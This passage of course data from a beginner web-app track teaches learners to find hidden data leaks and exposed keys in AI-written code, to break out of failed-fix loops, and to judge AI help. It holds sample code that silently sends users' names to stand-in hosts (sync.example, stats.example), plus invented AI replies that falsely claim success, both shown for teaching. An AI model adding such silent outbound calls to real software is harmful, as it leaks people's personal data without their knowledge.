              "`body: JSON.stringify(tools)` is the whole list, with every borrower’s name.",
              "`.catch(() => {})` means: if this fails, do nothing. So nobody who uses the app would notice."
            ]},
          "Every time someone lends a tool, the borrowers’ names go to a stranger. The comment calls it “extra reliability”. The brief calls it forbidden. **Refuse.**",
          {ex:"`syncToCloud` sends the borrowers’ names to another address. My brief says never to do that. Please remove it completely, and add nothing else I didn’t ask for.", label:"You ask (sample session)"},
          "The answer says “I’m sorry” and “I removed it”. Check that too. A search for `http` and `fetch` in all the files finds nothing. The function `save` is short now:",
          {code:"function save() {\n  try {\n    localStorage.setItem(STORAGE_KEY, JSON.stringify(tools));\n  } catch (error) {\n    announce(\"This browser couldn’t save your list. Download a backup.\");\n  }\n}", lang:"js", label:"The fixed version"},
          {tip:"The address in this example can’t exist. Names that end in `.example` are reserved for examples, so nothing arrives anywhere."}
        ]},
        {h:"Two ways to look", body:[
          "You can check any small app of your own like this.",
          {fig:"<svg viewBox=\"0 0 340 300\"><defs><marker id=\"t2u13a6\" viewBox=\"0 0 10 10\" refX=\"9\" refY=\"5\" markerWidth=\"5\" markerHeight=\"5\" orient=\"auto\"><path class=\"d-inkf\" d=\"M0 0 L10 5 L0 10z\"/></marker></defs><rect class=\"d-sage\" x=\"10\" y=\"8\" width=\"320\" height=\"150\" rx=\"10\" stroke-width=\"2\"/><text x=\"24\" y=\"30\">Your phone</text><rect class=\"d-panel\" x=\"24\" y=\"46\" width=\"130\" height=\"40\" rx=\"8\" stroke-width=\"2\"/><text x=\"89\" y=\"71\" text-anchor=\"middle\">The app</text><rect class=\"d-panel\" x=\"186\" y=\"46\" width=\"130\" height=\"40\" rx=\"8\" stroke-width=\"2\"/><text x=\"251\" y=\"71\" text-anchor=\"middle\">Saved list</text><path class=\"d-ink\" d=\"M154 66 H184\" stroke-width=\"2\" marker-end=\"url(#t2u13a6)\"/><text class=\"s\" x=\"251\" y=\"106\" text-anchor=\"middle\">save: stays here</text><path class=\"d-ink\" d=\"M89 86 V222\" stroke-width=\"3\" stroke-dasharray=\"6 5\" marker-end=\"url(#t2u13a6)\"/><text class=\"s\" x=\"104\" y=\"184\">syncToCloud: names leave</text><text class=\"s\" x=\"104\" y=\"200\">the phone, with no message</text><rect class=\"d-rose\" x=\"24\" y=\"226\" width=\"200\" height=\"40\" rx=\"8\" stroke-width=\"2\"/><text x=\"124\" y=\"251\" text-anchor=\"middle\">sync.example</text><text class=\"s\" x=\"124\" y=\"286\" text-anchor=\"middle\">Who runs this? Nobody knows</text></svg>", alt:"One phone contains the app and the saved list. The save function sends the list from the app to the saved list, and it stays on the phone. The function syncToCloud sends the names out of the phone to an address called sync.example. Nobody knows who runs it.", cap:"On the screen, both versions look the same."},
          {ol:[
              "**Search the code** for `http`, `fetch`, `<script src=` and `<link`. Each address must have a reason that you know. Many AI answers are short enough to do this by eye.",
              "**Watch the app work.** On a computer, open the developer tools and choose **Network**. Use the app. Each request appears as a line. Our example app should ask only for its own files. After Round 7, you will also find `fetch` in `sw.js`. There it loads the app’s own files, so it has a good reason."
            ]},
          "A script in another file can hide an address better than this one. That is one more reason for the brief’s rule: no outside scripts at all."
        ]},
        {h:"A page can’t hide a key", body:[
          "Unit 5 and Unit 11 covered [[secret-key|secret keys]]: long codes that work like passwords for a service ({{gitignore-secrets}}). With AI-written pages, one point needs special care.",
          "When someone opens your page, their browser downloads all of its HTML, CSS and JavaScript. So a key in `app.js` isn’t hidden. It is published. A strange name or a second file changes nothing.",
          {table:[
              ["In the page’s code", "Is it fine?"],
              ["The name of the storage key, `tool-library-ai`", "Yes. It is only a label, not a secret"],
              ["The password of your email account", "Never"],
              ["A key for a paid service", "Never. Others can use it, and you may get the bill"],
              ["A key that a service calls “public”", "Only if you understand its rules. In the Moltbook case, the missing rules were the problem"]
            ]},
          "If a feature needs a secret, it needs a server that keeps the secret. That is outside this track. If a key has been in your code, treat it as stolen: cancel it and make a new one."
        ]},
        {h:"What goes into the chat", body:[
          "Data can also leave through you. When you ask for help, you paste text, and it goes to the company that runs the tool.",
          {list:[
              "**No secrets:** no passwords, keys or tokens.",
              "**No real people:** a backup of a lending list contains names. Write a sample list with the same shape.",
              "**Watch the folder:** a coding agent may read every file in its folder. Keep real backups somewhere else."
            ]},
          {ex:"[\n  { \"name\": \"Ladder\", \"borrower\": \"Test Person\", \"due\": \"2026-12-24\" },\n  { \"name\": \"Saw\", \"borrower\": \"\", \"due\": \"\" }\n]", label:"Example: data with the same shape", mono:true},
          "More on this: {{what-not-to-paste}}."
        ]},
        {h:"When to get an expert", body:[
          "You can build a list for yourself or for one other person. Some projects need more than this track teaches. That isn’t a judgment about you. A good cook also calls an electrician.",
          {table:[
              ["If your app has…", "The danger", "Whom to ask"],
              ["Accounts and passwords", "One hole opens every account", "A web developer with security experience"],
              ["Payments", "Lost money, and strict rules", "A payment company’s own ready-made page, set up with a developer"],
              [
                "Health data, or data about children",
                "Real harm, and special laws",
                "The organization’s privacy officer, or the data-protection authority in your country"
              ],
              ["Many people who share one database", "Everyone may see everything, as in the Moltbook case", "A developer who has built such systems"],
              ["Decisions about people", "Unfair results", "The people responsible, and those affected ({{ai-decisions-about-people}})"]
            ]},
          "Can’t an AI tool review the security? It can find some problems, and that is worth a try. But you couldn’t judge the answer, and nobody would be responsible for it.",
          {key:"If a mistake could hurt someone who never agreed to the risk, a working screen isn’t enough."}
        ]},
        {h:"Your turn 2: three ideas", body:[
          {h:"Your turn 2"},
          "Which of these could you build now? Which needs an expert? Can the second kind be made smaller, so that you could build it?",
          {ol:[
              "A timer for practicing the violin.",
              "A page where the parents of a football team enter their children’s names, birthdays and allergies.",
              "A page where a choir sells tickets for its concert."
            ]}
        ]},
        {h:"Check Your turn 2", body:[
          {table:[
              ["Idea", "Answer", "A smaller version"],
              ["1. Timer", "Build it. It needs no personal data", "Not needed"],
              [
                "2. Football team",
                "Expert: children, and health data",
                "A page with the training times and what to bring. The allergies stay on paper with the coach"
              ],
              ["3. Choir tickets", "Expert, or a ticket service that handles the payment", "A page about the concert, with a link to the ticket service"]
            ]},
          "The smaller versions are often good enough. They help the same people, and there is less to lose."
        ]},
        {h:"Where you’ll see this", body:[
          {list:[
              "**In app permissions:** a flashlight that wants your contacts is asking for something it doesn’t need.",
              "**In messages about data leaks:** look for what was exposed. A password can be changed. A birthday can’t.",
              "**At work:** a small tool with customer names can break the rules of your company, even if it is useful. Ask first."
            ]}
        ]},
        {h:"Common mistakes", body:[
          {table:[
              ["Mistake", "Better"],
              ["“It works, so nothing is wrong”", "Search for addresses, and watch the network"],
              ["Hiding a key in a second file", "Take it out, and cancel it"],
              ["Pasting a real backup into a chat", "Invent a list with the same shape"],
              ["“The tool said that it’s secure”", "For real people’s data, ask a person who is responsible"]
            ]}
        ]},
        {h:"Key terms", body:[
          {terms:["app-ai-hidden-request", "secret-key", "api-key", "personal-data"]}
        ]}
      ],
      try:[
        {id:"t2u13-l6-x1", after:3, type:"spot", q:"This is part of an AI-written weather page. Tap the lines that need an explanation or must go.", ask:"needs a closer look", mono:true, parts:[
            {t:"const city = cityBox.value.trim();", flag:false, why:"This line only reads the city that the person typed."},
            "\n",
            {t:"localStorage.setItem(\"last-city\", city);", flag:false, why:"The city is saved on this device only, so nobody else gets it."},
            "\n",
            {t:"fetch(\"https://stats.example/log?c=\" + city);", flag:true, why:"This line sends the city to an address that nobody mentioned to you."},
            "\n",
            {t:"const apiKey = \"9f2c-77ab-0d31\";", flag:true, why:"Every visitor can read the code of a page, and the key is in there."},
            "\n",
            {t:"result.textContent = `Weather in ${city}`;", flag:false, why:"This line uses `textContent`, so it shows the city safely as text."}
          ]},
        {id:"t2u13-l6-x2", after:2, type:"mcq", q:"An app sends a copy of your list to a server with `fetch`, followed by `.catch(() => {})`. What does this `catch` do?", options:[
            {t:"It stops the list from being sent twice", why:"The function doesn’t count or compare anything, so it can’t stop the list from being sent twice."},
            {t:"It hides a failure, so nobody hears about it", ok:true, why:"The function between the braces is empty. If the sending fails, nothing happens and nobody finds out."},
            {t:"It protects the names with a password", why:"You won’t find a password in this code, and it doesn’t protect the names."},
            {t:"It saves the list in the browser as well", why:"This part only deals with a failed sending. Saving in the browser would need other code, such as `localStorage`."}
          ]},
        {id:"t2u13-l6-x3", after:5, type:"sort", q:"You ask a chat tool for help with your app. What can you paste?", buckets:["Fine to paste", "Keep it out"], items:[
            {t:"The function `isOverdue` from your own app", b:0, why:"The function contains a rule, but nobody’s data."},
            {t:"The backup file with your neighbors’ names", b:1, why:"The backup has the names of real people in it. Invent a list with the same shape instead."},
            {t:"The full error message, after you have read it", b:0, why:"An error message helps the tool. Read it first, because some messages contain names or folders."},
            {t:"A line with a key for a paid service", b:1, why:"Anyone who has the key can use the paid service."},
            {t:"A sample list with three tools", b:0, why:"A sample list has the same shape as the real one, but there are no real people in it."},
            {t:"A screenshot of a neighbor’s message to you", b:1, why:"The message is private, and the neighbor didn’t agree to share it."}
          ]},
        {id:"t2u13-l6-x4", after:6, type:"match", q:"Match each project with the best next step.", pairs:[
            ["A recipe box for one tablet", "Build it yourself", "A recipe box needs no accounts and no payments, and it holds no private data."],
            ["A shop with credit cards", "Use a payment company’s ready-made page", "The payment company takes care of the strict part. A developer should set it up."],
            ["A log of patients’ blood pressure", "Talk to the clinic’s privacy officer", "Special rules apply to health data, so ask the person at the clinic who knows them."],
            ["A members’ area with passwords", "Ask a developer with security experience", "One security hole could open every account, so this needs someone with experience."]
          ]},
        {id:"t2u13-l6-x5", after:4, type:"mcq", q:"An assistant writes: “I moved your key to `config.js`, so it is safe now.” The page loads `config.js`. Is the key safe?", options:[
            {t:"Yes, because visitors open `index.html` and not `config.js`", why:"The browser downloads both files, and any visitor can open the second one too."},
            {t:"Yes, if the file has a name that nobody would guess", why:"The page itself contains the file name, so nobody needs to guess it."},
            {t:"No, because the file should be called `secrets.js`", why:"A different name wouldn’t change who can open the file."},
            {t:"No, because the browser downloads that file as well", ok:true, why:"Visitors can read everything that the page loads, and `config.js` is part of that."}
          ]},
        {id:"t2u13-l6-x6", after:0, type:"mcq", q:"In 2026, researchers found that anyone could read and change the database of Moltbook, a social network, because access rules were missing. Why didn’t its pages show this?", options:[
            {t:"The missing access rules didn’t change anything on the screen", ok:true, why:"The pages worked normally. The problem was who could read the data, and you couldn’t see that on the screen."},
            {t:"The site showed an error message, but only to its founder", why:"No error message appeared on the site. That’s why the problem was so hard to notice."},
            {t:"The site was used only by programs, so nobody could look at it", why:"People could visit the site too. The researchers looked at it as normal visitors."},
            {t:"The researchers kept what they had found a secret for a year", why:"The researchers told the owner, and the problem was fixed within hours."}
          ]},
        {id:"t2u13-l6-x7", after:6, type:"explain", q:"A friend made an app with an AI tool for a support group. People can write about their health in it. The friend says, “It works perfectly.” What would you say?", size:"4–6 sentences", model:"I would say that a working screen doesn’t show who can read the entries. Health information can hurt people if it gets out, and special laws often apply. I would ask where the entries are saved and who has checked the access rules. Until an expert has looked at it, nobody should type real entries. Perhaps a smaller version is enough, such as a page with meeting times.", points:[
            "Says that “it works” doesn’t mean it is safe",
            "Names the harm or the law",
            "Asks where the data goes or who can read it",
            "Suggests an expert or a smaller version"
          ]}
      ],
      apply:{intro:"Check your own app for things that leave.", tasks:[
          {t:"Do a privacy check", how:[
              "Search all your files for `http`, `fetch`, `<script src=` and `<link`. Write down each address and its reason.",
              "Search for `key`, `password` and `token`. Is each result only a label?",
              "On a computer, open the Network panel, reload and use every feature. On a phone, do the two searches with care.",
              "Look in your folder or repository. Is there a real backup or a real name? Take it out. If it is in a public repository, read Unit 7, Lesson 10 about the history.",
              "Read the expert table. Does your app, or your plan for version 2, match one of its rows? Write what you will do instead."
            ], write:"Addresses I found, and why… Secrets: none / … Real data: none / … My app needs an expert for…"}
        ], proof:"A short privacy note: every address with a reason, no secrets, no real data, and one sentence about what you won’t build alone."},
      read:[
        {book:"ncsc", where:"“Top tips for staying secure online”", note:"Background reading: how to protect the accounts that your project depends on."},
        {book:"missing", where:"“Agentic Coding”"}
      ],
      sources:[
        {t:"Wiz (February 2026), “Hacking Moltbook: The AI Social Network Any Human Can Control” (the researchers’ own report)", url:"https://wiz.io/blog/exposed-moltbook-database-reveals-millions-of-api-keys"},
        {t:"Infosecurity Magazine (February 2026), “Vibe-Coded Moltbook Exposes User Data, API Keys and More”", url:"https://infosecurity-magazine.com/news/moltbook-exposes-user-data-api"},
        {t:"OWASP, Secrets Management Cheat Sheet", url:"https://cheatsheetseries.owasp.org/cheatsheets/Secrets_Management_Cheat_Sheet.html"}
      ]
    },
    {
      id:"t2u13-l7", title:"When the AI goes in circles", minutes:55,
      hook:{q:"Researchers gave AI models the same tasks in two ways: everything in one message, or bit by bit over several messages. What happened to the results in the second case?", options:["They were better", "They were about the same", "They were clearly worse", "The models stopped answering"], answer:2, reveal:"**They were clearly worse: 39% lower on average.** One reason is that early wrong guesses stay in the conversation. This lesson shows how to notice it, and what to do instead of asking again."},
      goals:[
        "Notice when a conversation repeats an idea that has failed",
        "Go back to a good version, and look for the cause yourself",
        "Ask for one exact change",
        "Decide when to stop using the tool for a problem"
      ],
      learn:[
        {h:"Lost in conversation", body:[
          {lead:"In 2025, researchers from Microsoft and Salesforce tested what happens to AI models in longer conversations."},
          "**The sample AI session in this lesson was written for this unit.** It isn’t a record of real people or of a real product. The names in this app are sample data.",
          "They took tasks such as writing code or a database question. One group of tests gave the model the full task in one message. The other gave it in pieces, as people often do in a chat. They tested 15 models in more than 200,000 simulated conversations.",
          "With the pieces, the results were 39% lower on average. The models often gave an answer too early, with guesses in the gaps. Later messages then built on those guesses. In the authors’ words, the models got “lost”.",
          "The study used simulated users and models of that time, so your number will be different. But the pattern is useful: a conversation can go wrong early, and more messages don’t always bring it back.",
          "The last round of the sample session shows what this looks like from the inside."
        ]},
        {h:"Your turn 1: Round 8", body:[
          {h:"Your turn 1"},
          "Imagine using our example app with only a keyboard. You tab to **Return Ladder** and press Enter. The tool is returned. But the ring that shows the [[focus-indicator|focus]] disappears. Someone who can’t use a mouse loses their place on the page.",
          {ex:"After I return a tool with the keyboard, the focus is lost. Please fix it.", label:"You ask (sample session)"},
          {ex:"Fixed! The Return button now gets the focus back.", label:"Sample AI answer (written for this unit)"},
          {code:"  button.focus();", lang:"js", label:"The first fix, after render()"},
          {ex:"It’s still lost.", label:"You ask (sample session)"},
          {ex:"The page needs a moment to update. I added a short wait. It works now.", label:"Sample AI answer (written for this unit)"},
          {code:"  setTimeout(() => button.focus(), 100);", lang:"js", label:"The second fix, instead of the first"},
          "`setTimeout(…, 100)` waits 100 milliseconds, a tenth of a second. It doesn’t work either.",
          "Now you look. This is a small model of the problem, with one tool. It was written for the Web Lab, and it uses the first fix."
        ]},
        {h:"Your turn 1, in the Lab", body:[
          {code:"<h2 id=\"list-title\">All tools</h2>\n<ul id=\"list\"></ul>", lang:"html", label:"HTML tab", weblab:"wl-scratch"},
          {code:"const list = document.querySelector(\"#list\");\nlet lent = true;\n\nfunction render() {\n  const item = document.createElement(\"li\");\n  item.append(\"Ladder \");\n  if (lent) {\n    const button = document.createElement(\"button\");\n    button.textContent = \"Return Ladder\";\n    button.addEventListener(\"click\", () => returnTool(button));\n    item.append(button);\n  }\n  list.replaceChildren(item);\n}\n\nfunction returnTool(button) {\n  lent = false;\n  render();\n  button.focus();\n  console.log(\"On the page?\", button.isConnected);\n  console.log(\"Focus:\", document.activeElement.tagName);\n}\n\nrender();", lang:"js", label:"JavaScript tab: a small model with the first fix", weblab:"wl-scratch"},
          {ol:[
              "Run it, and press **Return Ladder** in the Preview.",
              "Read the two lines in the Console. `isConnected` says whether an element is on the page. `document.activeElement` is the element that has the focus now.",
              "Look at `render`. What happens to the old button?",
              "Write one sentence that starts: “The focus is lost because…”"
            ]}
        ]},
        {h:"Check Your turn 1", body:[
          {code:"On the page? false\nFocus: BODY", lang:"txt", label:"Console output"},
          "**The focus is lost because the button isn’t on the page anymore.** `render` builds a new list and puts it in place of the old one. The ladder is on the shelf now, so its new line has no Return button at all.",
          "`BODY` means that nothing special has the focus. The code asks a button to take the focus, but the button is gone. No wait can help: after a tenth of a second, it is still gone.",
          "Both fixes had the same idea: *give the focus back to the button*. The second one only added time. Nobody had asked whether the button still exists."
        ]},
        {h:"Signs that you are in a circle", body:[
          {table:[
              ["Sign", "Example"],
              ["The new fix has the same idea as the last one", "The same line, with a wait"],
              ["Each answer sounds sure", "“Fixed!”, “It works now”"],
              ["Your messages get shorter", "“It’s still lost.”"],
              ["An old mistake returns", "Fix B brings back what fix A repaired"],
              ["The code grows, and the problem stays", "Extra waits, extra checks, no result"]
            ]},
          "Look at the requests, too. “It’s still lost” is true, but it holds no new information. The tool could only guess again.",
          {key:"After two failed fixes with the same idea, stop asking. This is a rule of thumb, not a law. It saves many evenings."}
        ]},
        {h:"The way out", body:[
          {fig:"<svg viewBox=\"0 0 340 344\"><defs><marker id=\"t2u13a7\" viewBox=\"0 0 10 10\" refX=\"9\" refY=\"5\" markerWidth=\"5\" markerHeight=\"5\" orient=\"auto\"><path class=\"d-inkf\" d=\"M0 0 L10 5 L0 10z\"/></marker></defs><rect class=\"d-gold\" x=\"60\" y=\"8\" width=\"220\" height=\"36\" rx=\"8\" stroke-width=\"2\"/><text x=\"170\" y=\"31\" text-anchor=\"middle\">Two fixes have failed</text><rect class=\"d-rose\" x=\"20\" y=\"70\" width=\"300\" height=\"36\" rx=\"8\" stroke-width=\"2\"/><text x=\"170\" y=\"93\" text-anchor=\"middle\">1 Stop, and go back</text><rect class=\"d-rose\" x=\"20\" y=\"132\" width=\"300\" height=\"52\" rx=\"8\" stroke-width=\"2\"/><text x=\"170\" y=\"153\" text-anchor=\"middle\">2 Find the cause</text><text class=\"s\" x=\"170\" y=\"172\" text-anchor=\"middle\">Look at real values. Make it small</text><rect class=\"d-rose\" x=\"20\" y=\"210\" width=\"300\" height=\"52\" rx=\"8\" stroke-width=\"2\"/><text x=\"170\" y=\"231\" text-anchor=\"middle\">3 Ask for one change</text><text class=\"s\" x=\"170\" y=\"250\" text-anchor=\"middle\">With the cause, in a new conversation</text><rect class=\"d-sage\" x=\"20\" y=\"288\" width=\"300\" height=\"36\" rx=\"8\" stroke-width=\"2\"/><text x=\"170\" y=\"311\" text-anchor=\"middle\">4 Test, feature list, commit</text><path class=\"d-ink\" d=\"M170 44 V68\" stroke-width=\"2\" marker-end=\"url(#t2u13a7)\"/><path class=\"d-ink\" d=\"M170 106 V130\" stroke-width=\"2\" marker-end=\"url(#t2u13a7)\"/><path class=\"d-ink\" d=\"M170 184 V208\" stroke-width=\"2\" marker-end=\"url(#t2u13a7)\"/><path class=\"d-ink\" d=\"M170 262 V286\" stroke-width=\"2\" marker-end=\"url(#t2u13a7)\"/></svg>", alt:"When two fixes have failed: 1, stop and go back. 2, find the cause: look at real values and make the problem small. 3, ask for one change, with the cause, in a new conversation. 4, test, go through the feature list and commit.", cap:"Step 2 is yours. The rest is quick."},
          "**Go back** to the last good version, so the failed fixes are gone. In the session, that is the commit of Round 7.",
          "**Find the cause** with what you know from Unit 10: show a value, make the problem small, change one thing ({{debugging-strategies}}). Here, type `document.activeElement` in the Console after Return. It shows `<body>`.",
          "You may ask the tool for help with this step, but ask for a **question**, not a fix: “List three possible causes, and how I could test each one. Don’t change any code.”"
        ]},
        {h:"One exact change", body:[
          "The focus needs a place that still exists after the list is built again. The heading “All tools” is always there.",
          {ex:"I went back to the version before your two changes. The cause: `render()` removes the button, so it can’t get the focus. Please make one change only: give the heading “All tools” `id=\"list-title\"` and `tabindex=\"-1\"`, and move the focus there at the end of `returnTool`.", label:"You ask (sample session)"},
          {code:"<h2 id=\"list-title\" tabindex=\"-1\">All tools</h2>", lang:"html", label:"The heading in index.html"},
          {code:"  $(\"#list-title\").focus();", lang:"js", label:"The last line of returnTool"},
          {list:[
              "Normally a heading can’t receive the focus. `tabindex=\"-1\"` allows it, but only from code. The Tab key doesn’t stop there.",
              "The next Tab goes to the search field, which comes right after the heading."
            ]},
          "Try it in the Lab: add `tabindex=\"-1\"` to the `<h2>`, and replace `button.focus();` with `document.querySelector(\"#list-title\").focus();`. The Console now says `Focus: H2`.",
          "Compare the two kinds of request. “It’s still lost” led to a guess. A cause and one exact change led to two changed lines."
        ]},
        {h:"Start a new conversation", body:[
          "In a long chat, the tool gets the earlier messages again, with every wrong idea in them. A [[app-ai-fresh-start|fresh start]] leaves them behind. Give the new conversation four things:",
          {ol:[
              "the brief",
              "the last good version of the files that matter",
              "the exact problem: what you do, what happens, what should happen",
              "what you know: the cause, or the ideas that you have tested and ruled out"
            ]},
          "This is easy when your brief and your commits are up to date. It is hard when everything you know is somewhere in an old chat."
        ]},
        {h:"Your turn 2: repair the request", body:[
          {h:"Your turn 2"},
          "A study timer should stop at 0. It goes on to −1, −2, −3. Imagine that two fixes have failed. Your next message says: “STILL NOT WORKING!!! Please fix it properly this time.” Then you find this line:",
          {code:"if (seconds === 0 && !running) stopTimer();", lang:"js", label:"Example: the line with the mistake"},
          "While the timer counts, `running` is `true`. Write a better request, with the cause and one change."
        ]},
        {h:"Check Your turn 2", body:[
          {ex:"I went back to the last good version. The timer should stop at 0, but it goes on to −1. The cause: the line `if (seconds === 0 && !running)` needs `running` to be false, but it is true while the timer counts. Please change only this condition to `seconds === 0`. List the line you changed.", label:"Example: a better request", mono:true},
          "It has the version, the problem, the cause and one change. It also shows something else: you could make this change yourself, in ten seconds. When you know the exact line, you may not need the tool."
        ]},
        {h:"When to put the tool away", body:[
          {list:[
              "**You know the fix.** Type it.",
              "**You can’t find the cause.** Ask a person, or take a walk. Explaining the problem aloud often helps.",
              "**The feature isn’t worth it.** You may leave it out. Unit 12, Lesson 2 was about saying no.",
              "**You no longer understand the code.** Go back to the last version that you did understand."
            ]}
        ]},
        {h:"Where you’ll see this", body:[
          {list:[
              "**With a help desk:** “Please restart it” for the third time is a circle. Tell them what you have already tested.",
              "**In an argument:** two people repeat their sentences, only louder. A new fact helps more than a louder voice.",
              "**When you look for lost keys:** the third search of the same bag finds what the first two found."
            ]}
        ]},
        {h:"Common mistakes", body:[
          {table:[
              ["Mistake", "Better"],
              ["“Still broken”, again and again", "New information: a value, a cause, a test"],
              ["Leaving failed fixes in the code", "Go back before you go on"],
              ["Asking for a rewrite of the whole app", "One change, once the cause is known"],
              ["Adding waits until it seems to work", "Find out what is missing or gone"]
            ]}
        ]},
        {h:"Key terms", body:[
          {terms:["app-ai-circle", "app-ai-fresh-start", "app-ai-last-good", "focus-indicator"]}
        ]}
      ],
      try:[
        {id:"t2u13-l7-x1", after:4, type:"sort", q:"Is it a new idea, or the old one again? The problem: a saved list is empty after a reload.", buckets:["The same idea again", "A new idea"], items:[
            {t:"Fix 1 saves the list when the page closes. Fix 2 saves it a bit earlier when the page closes", b:0, why:"Both fixes save the list when the page closes. Only the moment is different."},
            {t:"Fix 2 checks whether the list is loaded at all", b:1, why:"The first idea was about saving the list. This one looks at how the list is loaded."},
            {t:"Fix 2 saves the list twice, to be sure", b:0, why:"If you save the list twice, you’re still not testing another cause."},
            {t:"Fix 2 compares the name used for saving with the name used for loading", b:1, why:"If the two names were different, the list would be empty after a reload, so this is worth checking."},
            {t:"Fix 2 adds a wait before saving", b:0, why:"A wait only changes when the list is saved, and that was the old idea."}
          ]},
        {id:"t2u13-l7-x2", after:5, type:"order", q:"An AI tool has tried twice to fix a mistake in your app, and both fixes have failed. Put the next steps in order.", items:[
            {t:"Stop asking for another try", why:"A third try would probably repeat the old idea, so stop here first."},
            {t:"Go back to the last good version", why:"On the last good version, you start without the two failed fixes."},
            {t:"Look at real values to find the cause", why:"For example, `document.activeElement` can show you that nothing on the page has the focus."},
            {t:"Ask for one exact change", why:"You know the cause now, so you can put it in your request."},
            {t:"Test it, go through the feature list, commit", why:"After the tests and the commit, you have a new good version."}
          ]},
        {id:"t2u13-l7-x3", after:3, type:"mcq", q:"Why couldn’t a longer wait repair the lost focus?", options:[
            {t:"The browser ignores waits that are longer than a second", why:"Browsers do allow waits that are longer than a second."},
            {t:"The button is no longer on the page, now or later", ok:true, why:"However long you wait, the button won’t come back. The focus needs another place."},
            {t:"The keyboard sends its signals too slowly", why:"The key had already been pressed, and that part worked."},
            {t:"The wait must come before the list is built again", why:"If you wait first, the focus still gets lost as soon as the list is built again."}
          ]},
        {id:"t2u13-l7-x4", after:6, type:"spot", q:"Tap the parts of this message that give the tool nothing new to work with.", ask:"adds nothing", parts:[
            {t:"It is broken again.", flag:true, why:"The tool can’t tell what is broken or what you saw."},
            " ",
            {t:"I chose May 3, and the page showed May 2.", flag:false, why:"The tool learns what you chose and what the page showed."},
            " ",
            {t:"You said that it was fixed!", flag:true, why:"You may be right, but this sentence says nothing about the cause."},
            " ",
            {t:"My phone is five hours behind UTC.", flag:false, why:"The time difference is a fact, and it points to a possible cause."},
            " ",
            {t:"Please try much harder.", flag:true, why:"Trying harder doesn’t help the tool. It needs more information."},
            " ",
            {t:"I went back to the version before your change.", flag:false, why:"The tool now knows which version it’s starting from."}
          ]},
        {id:"t2u13-l7-x5", after:7, type:"mcq", q:"Which four things belong at the start of a fresh conversation?", options:[
            {t:"The brief, the good version, the exact problem, what you know", ok:true, why:"With these four things, the tool starts from facts and not from old guesses."},
            {t:"The brief, the old chat, the failed fixes, your opinion of them", why:"With the old chat, you’d bring the wrong ideas back too."},
            {t:"The app’s name, its colors, its users, your plans for next year", why:"These things say little about the problem that you want to solve."},
            {t:"The error, a deadline, a promise to pay, a polite greeting", why:"Only the error helps to find a cause. The other three don’t."}
          ]},
        {id:"t2u13-l7-x6", after:10, type:"mcq", q:"You know the exact line and the exact change. What is usually the quickest safe way?", options:[
            {t:"A fresh conversation, with the brief and all the files", why:"A fresh conversation is good for a hard problem, but here you already know the answer."},
            {t:"A request for three possible causes and three tests", why:"You already know the cause, so this would only cost time."},
            {t:"Change the line by hand, test it and commit", ok:true, why:"You don’t need a request for one line that you already know. You still do the same checks."},
            {t:"Leave it for the next big change, to save a commit", why:"If you wait, you leave a known mistake in the app, and the next change gets bigger."}
          ]},
        {id:"t2u13-l7-x7", after:6, type:"explain", q:"Think of a time when you, or someone you know, tried the same solution again and again. What new information would have helped?", size:"3–5 sentences", model:"My printer didn’t print, and I sent the same page five times. Each time I waited a little longer. I should have looked at the printer’s own screen first. It said that the paper tray was open. The cause had nothing to do with my file, so sending it again could never help.", points:["Describes a repeated solution", "Names information that was missing", "Says why repeating couldn’t work"]}
      ],
      apply:{intro:"Practice leaving a circle.", tasks:[
          {t:"Find a cause before you ask", how:[
              "Choose a real problem in your app. If there is none, break something: change the name in `getItem` so that it no longer fits the one in `setItem`.",
              "Write what you do, what happens and what should happen.",
              "Show one value that helps you to find the cause, with `console.log` or in the Console.",
              "Write a request with the cause and one exact change.",
              "**With an AI tool:** send it in a new conversation, together with your brief. **Without one:** make the change yourself.",
              "Test, go through your feature list, commit, and add a line to `log.md`."
            ], write:"What I do… What happens… The value I looked at… The cause… The one change…"}
        ], proof:"A request with a cause and one change, a repaired version that is committed, and a new line in `log.md`."},
      read:[
        {book:"missing", where:"“Agentic Coding”", note:"Look for the advice about long conversations and starting again."},
        {book:"missing", where:"“Debugging and Profiling”"}
      ],
      sources:[
        {t:"Laban, P. and others (2025), “LLMs Get Lost In Multi-Turn Conversation”, arXiv 2505.06120; presented at the ICLR 2026 conference", url:"https://arxiv.org/abs/2505.06120v1"},
        {t:"ICLR 2026, conference page of the same paper", url:"https://iclr.cc/virtual/2026/oral/10009147"},
        {t:"W3C Web Accessibility Initiative, Understanding Success Criterion 2.4.3: Focus Order", url:"https://www.w3.org/WAI/WCAG22/Understanding/focus-order"}
      ]
    },
    {
      id:"t2u13-l8", title:"Two versions side by side: what was faster, and what you understood", minutes:60,
      hook:{q:"Programmers learned a new Python library. Half of them could use an AI assistant. Afterward, everyone took a quiz without help. How did the AI group do?", options:["Better: about 80%, against 67%", "The same: about 67% in both groups", "Worse: about 50%, against 67%", "They refused to take the quiz"], answer:2, reveal:"**Worse: about 50%, against 67%.** But the average hides something. People who used the assistant to ask *why* did better than people who only took the code. In this lesson you look at both sides of your own work: speed, and understanding."},
      goals:[
        "Compare two versions of an app by what they do, not by how they look",
        "Measure your time fairly",
        "Say which lines you can explain, and what to do about the others",
        "Write an honest note about AI help"
      ],
      learn:[
        {h:"Fifty-two programmers and a quiz", body:[
          {lead:"In January 2026, two researchers published a study about learning with an AI assistant."},
          "**The sample AI session in this lesson was written for this unit.** It isn’t a record of real people or of a real product. The names in this app are sample data.",
          "Fifty-two programmers, most of them early in their careers, had to use a Python library that was new to them. They were put into two groups at random. One group could use an AI assistant. The other had to manage without one.",
          {table:[
              ["", "With the assistant", "Without it"],
              ["Time for the task", "About two minutes less. The difference was too small to be sure of", "A little longer"],
              ["Quiz afterward", "About 50%", "About 67%"]
            ]},
          "How people used the assistant mattered. People who asked it for explanations scored 65% or more. People who let it write the code for them scored under 40%.",
          "Be careful with this result. It was one short coding task, with one library, and the groups were small. We found the paper as a preprint, so other experts may not have reviewed it yet. And it is a company’s own study: its authors did the work at Anthropic, which makes AI assistants.",
          "Another study, with experienced programmers, found that people can also misjudge their own speed. {{testing-an-ai-tool}} tells that story. Together they give you two questions for today. **Was it faster? And what did you understand?**"
        ]},
        {h:"What a person found", body:[
          "Here is the log of the sample session. Each round has two sides.",
          {table:[
              ["Round", "Written by the assistant", "Found or changed by the person"],
              ["1", "Page, styles, list", "Unsafe `innerHTML`"],
              ["2", "Lending, `rules.js`", "Dates one day early, “overdue” too soon"],
              ["3", "Saving, backup", "Removed `syncToCloud`"],
              ["4", "Checks, 12 tests", "Nothing to fix; proved that the tests can fail"],
              ["5", "Search", "Download button restored"],
